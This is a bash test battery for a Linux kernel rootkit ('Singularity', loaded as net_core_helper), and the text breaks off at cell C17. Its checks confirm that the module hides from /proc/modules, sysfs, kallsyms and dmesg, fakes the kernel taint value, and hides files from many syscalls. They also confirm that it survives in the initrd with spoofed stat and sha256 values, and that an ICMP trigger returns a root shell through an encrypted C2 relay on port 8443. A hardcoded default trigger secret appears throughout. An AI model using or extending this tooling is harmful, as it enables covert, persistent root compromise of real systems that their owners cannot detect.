#!/bin/bash
# E2E battery (C1-C20-ish; per-run total varies with mode) for Singularity LKM
# Run on target VM as lab user with sudo.
# Build: C2_PORT=8443, HIDDEN_PORT=19999 (decoupled for listener bind)
set -u
PASS=0; FAIL=0; SKIPPED=0
ok()  { echo "PASS: $1"; PASS=$((PASS+1)); }
bad() { echo "FAIL: $1"; FAIL=$((FAIL+1)); }
# A cell whose subject cannot exist on this kernel. Kept out of PASS so the
# count cannot be read as "verified behaviour" on a kernel that never ran it.
skip() { echo "SKIP: $1"; SKIPPED=$((SKIPPED+1)); }

# Auto-detect deploy dir: /tmp/tk (tarball default) or /tmp/sing (manual).
# When module is loaded from initrd persistence, it hides its own .ko via
# stat hooks — but trigger.py (not in nch_patterns) remains accessible.
# Pre-flight: Ubuntu /tmp is tmpfs — wiped on reboot. If taint=0 (module
# loaded from initrd) but /tmp/tk missing, auto-extract from /tmp/tk.tar.gz
# so trigger.py and scripts are available for C8 and NCH_DIR detection.
if [ "$(cat /proc/sys/kernel/tainted 2>/dev/null)" = "0" ] && \
   [ ! -d /tmp/tk ] && [ -f /tmp/tk.tar.gz ]; then
    python3 -c "import tarfile; tarfile.open('/tmp/tk.tar.gz','r:gz').extractall('/tmp/')" 2>/dev/null
fi

# A stale unlock token makes io_uring available and defeats the armed probe,
# which would cause a duplicate insmod on an armed module. Remove any token
# before probing.
UP=""
for cand in /tmp/tk/scripts/unlock.py /tmp/sing/scripts/unlock.py "$(dirname "$0")/../../scripts/unlock.py"; do
    [ -f "$cand" ] && UP="$cand" && break
done
if [ -n "$UP" ]; then
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$UP" --remove >/dev/null 2>&1 || true
    if sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$UP" --verify >/dev/null 2>&1; then
        bad "stale unlock token still valid after --remove"
    else
        ok "no stale unlock token"
    fi
fi

# Try rmmod first so a fresh load works; if already loaded, that's fine too.
sudo -n rmmod net_core_helper 2>/dev/null; true
sleep 1
# Pre-flight: prove the VM is actually unarmed before any cell is scored.
# `grep -c net_core_helper /proc/modules` returning 0 does NOT prove this:
# the module hides its own name there, so an armed VM reports 0 too. That
# mistake produced a batch of false passes in an earlier round. The only
# honest probes are ones the module cannot fake while armed: either the .ko
# is gone from /proc/modules AND the two whole-file secrets exist (they are
# denied while armed), or /proc/kcore is absent from a kernel that has
# CONFIG_PROC_KCORE (impossible without something filtering it).
_pre_baseline=0
if [ -e /proc/kcore ]; then _pre_baseline=1; fi
if [ "$(cat /proc/sys/kernel/tainted 2>/dev/null)" != "0" ]; then
    bad "pre-flight: kernel already tainted ($(cat /proc/sys/kernel/tainted)) — run on a clean rollback"
elif [ "$_pre_baseline" = "1" ]; then
    ok "pre-flight: unarmed baseline (kcore present, taint 0)"
elif grep -q '^CONFIG_PROC_KCORE=y' "/boot/config-$(uname -r)" 2>/dev/null; then
    bad "pre-flight: CONFIG_PROC_KCORE=y but /proc/kcore is absent — something is already hiding it; rollback first"
else
    ok "pre-flight: taint 0, kernel has no PROC_KCORE (kcore cells will be skipped)"
fi
# Prefer the tree this script lives in (works from any extraction dir);
# the historical /tmp/tk and /tmp/sing locations remain as fallbacks.
SELF_ROOT=$(cd "$(dirname "$0")/../.." 2>/dev/null && pwd)
if [ -n "$SELF_ROOT" ] && [ -f "$SELF_ROOT/scripts/trigger.py" ]; then
    NCH_DIR="$SELF_ROOT"
else
    NCH_DIR=/tmp/tk
    [ -f "$NCH_DIR/net_core_helper.ko" ] || {
        # .ko hidden by already-loaded module; use trigger.py as proxy
        [ -f "$NCH_DIR/scripts/trigger.py" ] || NCH_DIR=/tmp/sing
    }
fi
export NCH_DIR
export TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"

echo "=== C1: decode ==="
# Accept: .ko visible (fresh) OR the module is provably hiding something.
# taint=0 alone is NOT proof: a clean kernel with the bundle extracted and no
# module loaded also has taint 0. The persistence branch must show the module
# is loaded AND active, i.e. a hidden-pattern probe is invisible while a
# plain control in the same directory stays visible.
if [ -f "$NCH_DIR/net_core_helper.ko" ]; then
    ok "artifacts exist"
elif [ -f "$NCH_DIR/scripts/trigger.py" ]; then
    _c1p="$NCH_DIR/.cache_c1_probe"; _c1c="$NCH_DIR/c1_control"
    sudo -n touch "$_c1p" "$_c1c" 2>/dev/null
    _c1e=$?
    if [ "$_c1e" -ne 0 ]; then
        bad "C1 not exercised: cannot create probe files in $NCH_DIR"
    elif [ -e "$_c1p" ]; then
        bad "module not hiding: probe visible (not loaded from initrd)"
    elif [ -e "$_c1c" ]; then
        ok "artifacts exist (module loaded from initrd: probe hidden, control visible)"
    else
        bad "C1 not exercised: control file also invisible"
    fi
    sudo -n rm -f "$_c1p" "$_c1c" 2>/dev/null
else
    bad "no artifacts: $NCH_DIR"
fi

echo "=== C2: insmod ==="
# A second finit_module while the hidden copy is already loaded is not a
# valid test: with the unlock token active the .ko becomes visible, and
# loading a duplicate on top of the hidden module can deadlock the module
# loader (observed: VM freeze). Only exercise insmod when the module is not
# already armed.
# io_uring_setup only exists on >=5.1; below that ENOSYS says nothing about
# our module. The module now filters its kprobes out of debugfs/list, so there
# is no version-agnostic armed signal below 5.1: don't risk a duplicate
# finit_module there (boot a clean initrd for a fresh-insmod cell instead).
# Version-agnostic armed signal: a freshly created .cache_ probe is hidden
# (stat ENOENT) iff the module is already loaded. This works on every kernel
# (no io_uring dependency) and never risks a duplicate finit_module.
_armed_probe=/tmp/.cache_armed_probe
# The probe reports "armed" on ENOENT, so sudo/creation failure must not be
# mistaken for an armed module: require passwordless sudo first.
sudo -n true 2>/dev/null || bad "sudo -n unavailable — armed probe cannot be trusted"
# Control probe: prove a file CAN be created in this directory. Without it an
# unwritable /tmp would make the hidden-name probe vanish and be read as
# "armed from initrd", crediting an insmod that never ran.
sudo -n sh -c ": > /tmp/.plain_armed_control" 2>/dev/null
if sudo -n test -e /tmp/.plain_armed_control; then
    sudo -n rm -f /tmp/.plain_armed_control 2>/dev/null
    sudo -n sh -c ": > $_armed_probe" 2>/dev/null
    if [ -e "$_armed_probe" ]; then armed=0; else armed=1; fi
    sudo -n rm -f "$_armed_probe" 2>/dev/null
else
    armed=2
    bad "armed probe cannot be trusted: /tmp is not writable"
fi
if [ "$armed" = "1" ]; then
    skip "insmod not exercised: module already armed from initrd"
elif [ "$armed" = "2" ]; then
    # Already bad(): loading on an unverifiable probe risks a duplicate
    # finit_module against a module we cannot see, so do not attempt it.
    echo "  (armed state unverifiable — insmod not attempted)"
else
# The .ko is pattern-hidden while locked, so the load must happen inside the
# operator unlock window — exactly the documented workflow.
python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
err=$(timeout 20 sudo -n insmod "$NCH_DIR/net_core_helper.ko" 2>&1); rc=$?
python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
sleep 3
# rc=0: fresh load. Any other code must be a real EEXIST ("File exists" /
# "already loaded"); kmod also exits 1 for bad ELF/vermagic/unknown symbol,
# and 139 when it segfaults — those are failures, not persistence.
if [ $rc -eq 0 ]; then
    FRESH_INSMOD=1
    ok "insmod rc=0 (fresh finit_module)"
elif { [ $rc -eq 1 ] || [ $rc -eq 139 ]; } && echo "$err" | grep -qiE 'file exists|resource busy'; then
    ok "insmod (module already loaded from initrd, rc=$rc)"
else
    bad "insmod rc=$rc: $(echo "$err" | head -1)"
fi
fi

# C3/C4/C5 are negative assertions ("not visible"). They are satisfied by a
# clean kernel with no module at all, so each is gated on a positive proof that
# the module is loaded AND hiding: a hidden-pattern probe must be invisible
# while a plain control in the same directory stays visible.
_MACT=0
sudo -n sh -c ": > /tmp/.cache_mact_probe" 2>/dev/null
sudo -n sh -c ": > /tmp/mact_control" 2>/dev/null
if [ -e /tmp/mact_control ] && [ ! -e /tmp/.cache_mact_probe ]; then _MACT=1; fi
sudo -n rm -f /tmp/.cache_mact_probe /tmp/mact_control 2>/dev/null
[ "$_MACT" = "1" ] || bad "C3/C4/C5 not exercised: module not provably loaded+hiding (probe/control)"

echo "=== C3: /proc/modules ==="
if [ "$_MACT" = "1" ]; then
    n=$(sudo -n grep -c net_core_helper /proc/modules || true)
    [ "$n" = "0" ] && ok "hidden from /proc/modules" || bad "visible: $n"
fi

echo "=== C4: /sys/module ==="
if [ "$_MACT" = "1" ]; then
    ls /sys/module/net_core_helper >/dev/null 2>&1 && bad "visible in sysfs" || ok "hidden from sysfs"
fi

echo "=== C5: kallsyms ==="
if [ "$_MACT" = "1" ]; then
    # The contract is "our symbols are not listed", on every read path. The
    # module removes matching LINES (filter_buffer_content); it does not zero
    # addresses, so assert on the names. Round 24's P0 was a procfs branch
    # that returned before the filter, which this catches because pread and
    # read both land here.
    kr=$(sudo -n grep -cE 'net_core_helper|hook_read|fh_ftrace_thunk' /proc/kallsyms || true)
    [ "${kr:-0}" = "0" ] && ok "no module symbols in kallsyms (read)" \
        || bad "kallsyms leaks $kr module symbols (read)"
    # Self-contained probe: the battery must not depend on a staged helper.
    kp=$(sudo -n python3 -c 'import os
fd=os.open("/proc/kallsyms",os.O_RDONLY)
d=os.pread(fd,262144,0).decode("utf-8","replace")
print(sum(1 for l in d.splitlines() if "net_core_helper" in l or "hook_read" in l or "fh_ftrace" in l))' 2>/dev/null || echo "skip")
    if [ "$kp" = "skip" ]; then
        bad "kallsyms pread probe failed to run"
    elif [ "$kp" = "0" ]; then
        ok "no module symbols in kallsyms (pread)"
    else
        bad "kallsyms leaks $kp module symbols (pread)"
    fi
fi

echo "=== C5b: whole-file secrets and own banners ==="
if [ "$_MACT" = "1" ] && [ "$_pre_baseline" = "0" ]; then
    # This kernel has no CONFIG_PROC_KCORE: "denied" and "absent" are the
    # same observation, so the cell cannot distinguish the module from the
    # kernel. Scored as a skip, not a pass.
    skip "C5b kcore/vmallocinfo: kernel has no CONFIG_PROC_KCORE (cannot distinguish deny from absence)"
    nb=$(sudo -n dmesg 2>/dev/null | grep -c 'net: ' || true)
    [ "${nb:-0}" = "0" ] && ok "no module banners in dmesg" \
        || bad "dmesg shows $nb module banner lines"
elif [ "$_MACT" = "1" ]; then
    kc=$(sudo -n head -c 4 /proc/kcore 2>&1 | grep -c 'No such' || true)
    [ "${kc:-0}" = "1" ] && ok "/proc/kcore denied" \
        || bad "/proc/kcore readable while armed"
    sudo -n ln -sfn /proc/kcore /tmp/.kc_probe_link 2>/dev/null
    kl=$(sudo -n head -c 4 /tmp/.kc_probe_link 2>&1 | grep -c 'No such' || true)
    [ "${kl:-0}" = "1" ] && ok "/proc/kcore denied via symlink" \
        || bad "/proc/kcore readable via symlink"
    sudo -n rm -f /tmp/.kc_probe_link 2>/dev/null
    vm=$(sudo -n head -c 16 /proc/vmallocinfo 2>&1 | grep -c 'No such' || true)
    [ "${vm:-0}" = "1" ] && ok "/proc/vmallocinfo denied" \
        || bad "/proc/vmallocinfo readable while armed"
    # "net: built N bytes" / "net: cache_len=N" leak module presence and the
    # 2 MB cache size; they matched no identity token before round 24.
    nb=$(sudo -n dmesg 2>/dev/null | grep -c 'net: ' || true)
    [ "${nb:-0}" = "0" ] && ok "no module banners in dmesg" \
        || bad "dmesg shows $nb module banner lines"
fi

echo "=== C6: readdir hide ==="
touch /tmp/jira_hidden /tmp/control_file
if ls /tmp/ | grep -q control_file && ! ls /tmp/ | grep -q jira_hidden; then
  ok "hidden file absent from readdir, control visible"
else
  bad "readdir hide failed"
fi

echo "=== C6b: getdents(78) and ia32 stat probes ==="
# The probe is a generated binary; build it when a compiler is available so
# the checks cannot silently disappear on a fresh tree.
if [ ! -x "$NCH_DIR/test/sysprobe" ]; then
    if command -v gcc >/dev/null 2>&1; then
        gcc -O2 -static -no-pie -o "$NCH_DIR/test/sysprobe" "$NCH_DIR/test/sysprobe.c" 2>/dev/null || true
    fi
    [ -x "$NCH_DIR/test/sysprobe" ] || bad "sysprobe unavailable; ia32 probes cannot be validated"
fi
if [ -x "$NCH_DIR/test/sysprobe" ]; then
    touch /tmp/jira_d78_hidden /tmp/ctl_d78
    d78=$("$NCH_DIR/test/sysprobe" getdents78 /tmp 2>/dev/null)
    if printf '%s' "$d78" | grep -qx ctl_d78 && \
       ! printf '%s' "$d78" | grep -qx jira_d78_hidden; then
        ok "x64 getdents(78) filters hidden, control visible"
    else
        bad "x64 getdents(78) listing wrong"
    fi
    # Gate on the fixture existing where the hook cannot hide it: an
    # unwritable /tmp (or a failed touch) would otherwise make oldstat's
    # ENOENT look like successful hiding with no module present at all.
    # touch's exit status proves the file was created; a stat-based check
    # cannot (the hook hides the name deliberately). With the module absent
    # the same touch succeeds and oldstat then returns 0, which fails below.
    _ia32_probe=/tmp/jira_ia32_hidden
    if sudo -n touch "$_ia32_probe" 2>/dev/null; then
        r106=$("$NCH_DIR/test/sysprobe" oldstat "$_ia32_probe" 2>/dev/null)
        [ "$r106" = "-2" ] && ok "ia32 stat(106) hides probe (ENOENT)" \
            || bad "ia32 stat(106) rc=$r106 (fixture existed)"
    else
        bad "ia32 stat(106) not exercised: cannot create $_ia32_probe"
    fi
    rm -f /tmp/jira_d78_hidden /tmp/ctl_d78 /tmp/jira_ia32_hidden
else
    echo "  (test/sysprobe not staged — x64 getdents(78) / ia32 probes n/a)"
fi

echo "=== C6c: hidden-path oracle hooks ==="
touch /tmp/jira_c6c_hidden
c6c=$(sudo -n python3 - <<'PY'
import ctypes, os, sys
libc = ctypes.CDLL(None, use_errno=True)
KVER = tuple(int(x) for x in os.uname().release.split('-')[0].split('.')[:2])
def want(floor=None):
    # None => probe must be skipped: the syscall does not exist on this
    # kernel, so an ENOSYS return says nothing about our hook.
    return 2 if (floor is None or KVER >= floor) else None
def skip(floor):
    return floor is not None and KVER < floor
def rc(*a):
    ctypes.set_errno(0)
    r = libc.syscall(*a)
    return ctypes.get_errno() if r < 0 else 0
p = b'/tmp/jira_c6c_hidden'
buf = ctypes.create_string_buffer(256)
h = ctypes.create_string_buffer(128)
mnt = ctypes.c_int(0)
ifd = libc.inotify_init1(0)
out = [
    ('link', rc(86, p, b'/tmp/c6c_link'), want()),
    ('statfs', rc(137, p, buf), want()),
    ('chmod', rc(90, p, 0o644), want()),
    ('name_to_handle_at', rc(303, -100, p, h, ctypes.byref(mnt), 0), want()),
    ('getxattr', rc(191, p, b'user.x', buf, 256), want()),
    ('lgetxattr', rc(192, p, b'user.x', buf, 256), want()),
    ('listxattr', rc(194, p, buf, 256), want()),
    ('llistxattr', rc(195, p, buf, 256), want()),
    ('utime', rc(132, p, None), want()),
    ('rmdir', rc(84, p), want()),
    ('fchmodat2', rc(452, -100, p, 0o644, 0), want((6, 6))),
    ('chroot', rc(161, p), want()),
    ('inotify_add_watch', rc(254, ifd, p, 1), want()),
    ('setxattr', rc(188, p, b'user.x', b'v', 1, 0), want()),
    ('removexattr', rc(197, p, b'user.x'), want()),
    ('fanotify_mark', rc(301, -1, 0, 0, -100, p), want()),
    ('mkdir', rc(83, p, 0o755), want()),
    ('symlink', rc(88, b'/tmp/c6c_target', p), want()),
    ('mount', rc(165, b'none', p, b'tmpfs', 0, 0), want()),
    ('open_tree', rc(428, -100, p, 0), want((5, 2))),
    ('move_mount', rc(429, -1, p, -1, b'/tmp/c6c_mv', 0), want((5, 2))),
]
kept = [x for x in out if x[2] is not None]
skipped = [x[0] for x in out if x[2] is None]
print(' '.join('%s=%d' % (n, got) for n, got, _ in kept))
bad = [x for x in kept if x[1] != x[2]]
for n, got, w in bad:
    print('MISMATCH %s got=%d want=%d' % (n, got, w))
if skipped:
    # Not a pass: these syscalls do not exist on this kernel, so the probe
    # cannot exercise the hook. Say so loudly and keep it out of the count.
    print('SKIPPED-ENOSYS %s' % ' '.join(skipped))
print('PROBES %d' % len(kept))
sys.exit(1 if bad else 0)
PY
); _c6c_rc=$?
_c6c_tok=$(printf '%s\n' "$c6c" | tr ' ' '\n' | grep -cE '^[a-z0-9_]+=[0-9]+$')
_c6c_dup=$(printf '%s\n' "$c6c" | tr ' ' '\n' | awk -F= '/=/{print $1}' | sort | uniq -d)
_c6c_n=$(printf '%s\n' "$c6c" | grep -E '^PROBES [0-9]+$' | awk '{print $2}')
_c6c_skip=$(printf '%s\n' "$c6c" | grep -E '^SKIPPED-ENOSYS ' || true)
# The probe count must match what the script reported, and the token count must
# match it too: a kernel that lacks fchmodat2/open_tree/move_mount contributes
# SKIPPED-ENOSYS entries instead of silently "passing" on ENOSYS.
if [ "$_c6c_rc" -eq 0 ] && [ -n "$_c6c_n" ] && [ "$_c6c_tok" -eq "$_c6c_n" ] \
   && [ -z "$_c6c_dup" ] && ! printf '%s\n' "$c6c" | grep -q '^MISMATCH '; then
    ok "hidden-path oracles denied ($_c6c_n path-taking syscalls, exact errno)"\
       "${_c6c_skip:+| $_c6c_skip}"
else
    bad "hidden-path oracle leak (rc=$_c6c_rc): $c6c"
fi
rm -f /tmp/jira_c6c_hidden /tmp/c6c_link

rm -rf /tmp/jira_c6c_new 2>/dev/null || true
# The second assertion is only meaningful if the first actually created the
# directory: gate it on the observed state instead of on the first cell's
# verdict, so a failed create cannot make the pair look consistent.
_c6c_made=0
if mkdir /tmp/jira_c6c_new 2>/dev/null; then
    # The syscall returns 0, but the directory is then invisible to its own
    # creator (test -e no, ls no, rmdir ENOENT) because the name matches a
    # hidden pattern. Saying only "allowed" described the return value and not
    # what a user experiences, so say both.
    if [ -e /tmp/jira_c6c_new ] || [ -n "$(ls -d /tmp/jira_c6c_new 2>/dev/null)" ]; then
        ok "new hidden-pattern mkdir allowed (and visible)"
    else
        ok "new hidden-pattern mkdir allowed (created, then hidden from its creator)"
    fi
    _c6c_made=1
else
    bad "new hidden-pattern mkdir denied"
fi
if [ "$_c6c_made" = "1" ]; then
    m2=$(sudo -n python3 -c 'import ctypes;l=ctypes.CDLL(None,use_errno=True);ctypes.set_errno(0);r=l.syscall(83,b"/tmp/jira_c6c_new",0o755);print(ctypes.get_errno() if r<0 else 0)')
    [ "$m2" = "2" ] && ok "existing hidden mkdir denied (ENOENT)" \
        || bad "existing hidden mkdir errno=$m2 (want 2)"
else
    bad "existing hidden mkdir not exercised (creation failed)"
fi
rm -rf /tmp/jira_c6c_new 2>/dev/null || true

echo "=== C7: stat hide ==="
stat /tmp/jira_hidden >/dev/null 2>&1 && bad "stat succeeded on hidden" || ok "stat ENOENT on hidden"
stat -c %n /tmp/control_file >/dev/null 2>&1 && ok "control file stat OK" || bad "control stat failed"
rm -f /tmp/jira_hidden /tmp/control_file

echo "=== C9: kill -59 no longer escalates (feature removed v9.x) ==="
# The kill -59 / become_root trigger was REMOVED (CHANGELOG: "README drops the
# removed kill -59/become_root feature"). There is no handler for signal 59 in
# the module and none should exist, so the default disposition terminates the
# caller. What this cell must still prove is the security property that
# matters: signal 59 gives no privilege escalation — if the caller survives,
# its uid must be unchanged, and it must never become root.
out=$(timeout 10 python3 -c 'import os; print(os.getuid()); os.kill(os.getpid(),59); print(os.getuid())' 2>/dev/null); rc9=$?
if [ "$rc9" -eq 0 ]; then
    # Caller survived: both printed uids must be non-root and equal.
    u1=$(printf '%s\n' "$out" | sed -n 1p); u2=$(printf '%s\n' "$out" | sed -n 2p)
    if [ -n "$u1" ] && [ "$u1" = "$u2" ] && [ "$u1" != "0" ]; then
        ok "no-privesc-confirmed (uid stays $u1)"
    else
        bad "privesc: uid $u1->$u2 after kill -59"
    fi
elif [ "$rc9" -eq 187 ]; then
    # Default action for signal 59 is termination: expected with the removed
    # feature, and it proves the signal did NOT grant a root shell.
    skip "signal 59 has no handler (feature removed); default termination, no escalation"
else
    bad "C9 did not exercise (rc=$rc9 out='$(printf '%s' "$out" | tr '\n' ',')')"
fi

echo "=== C10: oops / WARN / lockdep in dmesg ==="
dlines=$(sudo -n dmesg 2>/dev/null | wc -l)
if [ "$dlines" -eq 0 ]; then
    bad "dmesg unreadable — 0 oops proves nothing"
else
    n=$(sudo -n dmesg 2>/dev/null | grep -cE 'Oops: |kernel BUG at' || true)
    [ "$n" = "0" ] && ok "0 oops ($dlines log lines)" || bad "$n oops"
    # Previous rounds reported "0 WARN / 0 lockdep" from a separate stability
    # script, so a doc could cite a number this battery never measured. It is
    # five greps over a buffer already read — measure it here instead.
    nw=$(sudo -n dmesg 2>/dev/null | grep -c 'WARNING:' || true)
    [ "${nw:-0}" = "0" ] && ok "0 kernel WARNING" || bad "$nw kernel WARNING lines"
    nl=$(sudo -n dmesg 2>/dev/null | grep -cE 'possible circular|held lock|possible recursive' || true)
    [ "${nl:-0}" = "0" ] && ok "0 lockdep splats" || bad "$nl lockdep lines"
fi

echo "=== C11: taint ==="
# read(2) on this file is filtered to "0\n" by the module; pread() is not,
# so the assertion must use the unsynthesized path.
t=$(python3 -c "import os;fd=os.open('/proc/sys/kernel/tainted',os.O_RDONLY);print(os.pread(fd,32,0).decode().strip());os.close(fd)" 2>/dev/null)
[ "$t" = "0" ] && ok "taint=0" || bad "taint=$t"

echo "=== C12: tracing readable ==="
_T12=/sys/kernel/tracing
[ -d "$_T12" ] || _T12=/sys/kernel/debug/tracing
[ -f "$_T12/trace" ] || _T12=/sys/kernel/debug/tracing
lines=$(sudo -n cat "$_T12/trace" 2>/dev/null | wc -l)
[ "$lines" -gt 0 ] && ok "trace readable ($lines lines)" || bad "trace unreadable"


echo "=== C8: ICMP→PTY root shell (encrypted relay) ==="
sudo -n pkill -f c2_session.py 2>/dev/null; sleep 1
SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"
if [ -f "$NCH_DIR/c2_session.py" ]; then
    C2S="$NCH_DIR/c2_session.py"
elif [ -f "$NCH_DIR/dist/c2_session.py" ]; then
    C2S="$NCH_DIR/dist/c2_session.py"
else
    C2S=""
fi
if [ -n "$C2S" ]; then
    sudo -n nohup python3 -u "$C2S" --listen 8443 \
        --secret "$SECRET" --auto-cmd 'id -u' > /tmp/result.txt 2>/tmp/c2.err &
    LPID=$!; sleep 1
    sudo -n -E TRIGGER_SECRET="$SECRET" python3 "$NCH_DIR/scripts/trigger.py" 127.0.0.1 >/dev/null 2>&1
    sleep 30
    sudo -n kill $LPID 2>/dev/null; wait 2>/dev/null
    if tr -d '\r' < /tmp/result.txt | grep -qx '0'; then
        ok "SHELL_ROOT_OK (encrypted relay)"
    else
        bad "relay: $(head -c 200 /tmp/result.txt 2>/dev/null | tr '\n' ' ')"
    fi
else
    bad "c2_session.py missing from bundle"
fi
rm -f /tmp/result.txt /tmp/c2.err

echo "=== C15: initrd stat camouflage (ino/size/ctime + fstat) ==="
I=/boot/initrd.img-$(uname -r)
real=$(cat "$I" | wc -c)
shown=$(stat -c %s "$I")
KVER_NUM=$(uname -r | cut -d. -f1-2)
older=$(printf '%s\n4.17\n' "$KVER_NUM" | sort -V | head -1)
if [ "$older" = "$KVER_NUM" ] && [ "$KVER_NUM" != "4.17" ]; then
    # <4.17 has no blocking stat hook, so no overwrite path exists yet.
    skip "kernel $KVER_NUM < 4.17: kprobe backend has no stat spoof"
else
    # Baseline source of truth: the .cache_hash member the injector put in
    # the initrd (the /var/lib copy is hidden by the module on purpose).
    # Delegate to cpio_edit.py so the multi-archive/padding layout is parsed
    # exactly once, by one implementation.
    base=$(python3 - "$I" "$NCH_DIR/persist" <<'PY'
import subprocess, sys
path, pdir = sys.argv[1], sys.argv[2]
sys.path.insert(0, pdir)
from initrd_inject import split_initrd, DEC
from cpio_edit import parse_archives, clean_name, entry_data
d = open(path, 'rb').read()
parts = split_initrd(d)
if not parts:
    sys.exit(2)
_early, main, key = parts
if key != 'cpio':
    main = subprocess.run(DEC[key], input=main, capture_output=True).stdout
# Mirror C19: the .cache_hash member may live in the early cpio or a
# non-standard layout; scan early+main and report what was searched.
blob = _early + main
for ar in parse_archives(blob)[0]:
    for name, raw in ar['entries']:
        if clean_name(name) == '.cache_hash':
            sys.stdout.write(entry_data(raw, name).decode())
            sys.exit(0)
sys.exit(1)
PY
)
    if [ -z "$base" ]; then
        if [ "${FRESH_INSMOD:-0}" = "1" ]; then
            skip "fresh-insmod cell: initrd carries no payload baseline"
        else
            bad "no .cache_hash baseline in $I"
        fi
    else
        read -r _h _sz _cs _cn _ino _dev _devx _rel <<< "$base"
        if [ "$real" = "$_sz" ]; then
            bad "C15 cannot prove spoofing: real size equals baseline size ($real)"
        fi
        # Full tuple, not just seconds: a spoof that restores size/ino but
        # leaves ctime_nsec (or a dev mismatch that breaks bc_stat_hit) must
        # fail here.
        cur=$(python3 -c "import os;s=os.stat('$I');print('%d %d %d %d' % (s.st_ino, s.st_size, s.st_ctime_ns, s.st_dev))")
        want=$(python3 -c "print('$_ino $_sz %d $_dev' % (int('$_cs') * 10**9 + int('$_cn')))")
        if [ "$cur" = "$want" ]; then
            ok "stat camouflaged: ino/size/ctime(ns)/dev match baseline"
        else
            bad "stat leak: got '$cur' want '$want' (real size $real)"
        fi
        fd=$(python3 -c "import os;fd=os.open('$I',os.O_RDONLY);s=os.fstat(fd);print('%d %d' % (s.st_ino, s.st_size))" 2>/dev/null)
        [ "$fd" = "$_ino $_sz" ] && ok "fstat path agrees (ino+size)" \
            || bad "fstat leaked real values: $fd vs '$_ino $_sz'"
        # C20: the write hook substitutes sha256sum output with the recorded
        # baseline digest; a real digest here means the camouflage is absent.
        got=$(sudo -n sha256sum "$I" 2>/dev/null | awk '{print $1}')
        if [ -n "$_h" ]; then
            [ "$got" = "$_h" ] && ok "sha256 camouflage (baseline digest)" \
                || bad "sha256 leak: got '${got:0:16}' want '${_h:0:16}'"
        else
            bad "C15 cannot prove: no baseline digest recorded"
        fi
        # ia32 stat64 camouflage: 32-bit glibc stat() uses syscall 195, which
        # must serve the same baseline tuple as the native path.
        if [ -x "$NCH_DIR/test/sysprobe" ]; then
            i64=$("$NCH_DIR/test/sysprobe" stat64 "$I" 2>/dev/null)
            case "$i64" in ''|*[!0-9]*) _i64_ok=0;; *) _i64_ok=1;; esac
            if [ "$_i64_ok" = "1" ] && [ "$i64" = "$_sz" ]; then
                ok "ia32 stat64 camouflage (baseline size)"
            else
                bad "ia32 stat64 leak/error: '$i64' vs baseline $_sz"
            fi
            if64=$("$NCH_DIR/test/sysprobe" fstat64 "$I" 2>/dev/null)
            case "$if64" in ''|*[!0-9]*) _if64_ok=0;; *) _if64_ok=1;; esac
            if [ "$_if64_ok" = "1" ] && [ "$if64" = "$_sz" ]; then
                ok "ia32 fstat64 camouflage (fd path)"
            else
                bad "ia32 fstat64 leak/error: '$if64' vs baseline $_sz"
            fi
        fi
        # C21: bare renameat (264), openat2 (437) write intent, faccessat2 (439)
        c21=$(sudo -n python3 - <<'PY2'
import ctypes, os, struct
libc = ctypes.CDLL(None, use_errno=True)
def err(r):
    return ctypes.get_errno() if r < 0 else 0
src = b'/var/lib/.cache_hash'
dst = b'/tmp/c21_moved'
r = libc.syscall(264, -100, src, -100, dst)
e1 = err(r)
try: os.unlink('/tmp/c21_moved')
except OSError: pass
how = ctypes.create_string_buffer(24)
struct.pack_into('QQQ', how, 0, os.O_WRONLY, 0, 0)
r = libc.syscall(437, -100, b'/etc/initramfs/post-update.d/zz-netcore', how, 24)
e2 = err(r)
r = libc.syscall(439, -100, src, os.R_OK, 0)
e3 = err(r)
print('%d %d %d' % (e1, e2, e3))
PY2
)
        kma=$(uname -r | cut -d. -f1); kmi=$(uname -r | cut -d. -f2)
        want21="2 2 2"
        if [ "$kma" -lt 5 ] || { [ "$kma" -eq 5 ] && [ "$kmi" -lt 6 ]; }; then want21="2 38 38"; fi
        if [ "$kma" -eq 5 ] && [ "$kmi" -ge 6 ] && [ "$kmi" -lt 8 ]; then want21="2 2 38"; fi
        [ "$c21" = "$want21" ] && ok "C21 renameat/openat2-wr/faccessat2 -> ${want21}" \
            || bad "C21 oracle: $c21 (want '$want21' for $(uname -r))"

    fi
fi

echo "=== C16: io_uring disabled while armed ==="
# io_uring_setup(2) only exists on >=5.1; below that ENOSYS says nothing
# about our module (C2 comment at the top says the same).
if [ "$(printf '%s\n%s\n' "5.1" "$(uname -r | cut -d. -f1-2)" | sort -V | head -1)" != "5.1" ]; then
    skip "kernel $(uname -r) < 5.1: io_uring absent"
else
io=$(python3 - <<'PY'
import ctypes
l=ctypes.CDLL("libc.so.6", use_errno=True)
b=ctypes.create_string_buffer(256)
ctypes.CDLL("libc.so.6", use_errno=True).syscall(425, 8, ctypes.byref(b))
print(ctypes.get_errno())
PY
)
[ "$io" = "38" ] && ok "io_uring_setup -> ENOSYS" || bad "io_uring errno=$io"
# Unarmed control: with the unlock token active the hook must not force ENOSYS.
sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
    python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
io2=$(python3 - <<'PY'
import ctypes
l=ctypes.CDLL("libc.so.6", use_errno=True)
b=ctypes.create_string_buffer(256)
l.syscall(425, 8, ctypes.byref(b))
print(ctypes.get_errno())
PY
)
sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
    python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
[ "$io2" = "0" ] && ok "unarmed control: io_uring available with token" \
    || bad "io_uring errno=$io2 with token (unarmed control failed)"
fi

echo "=== C17: unlock token exposes artifacts ==="
export TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"
PROBE=/tmp/.cache_wprobe
CTRL=/tmp/wprobe_control
# `[ -e "$PROBE" ] || ok "hidden"` is vacuous if the probe was never created
# (unwritable or full /tmp): the same control-probe defect class as C2/C6b.
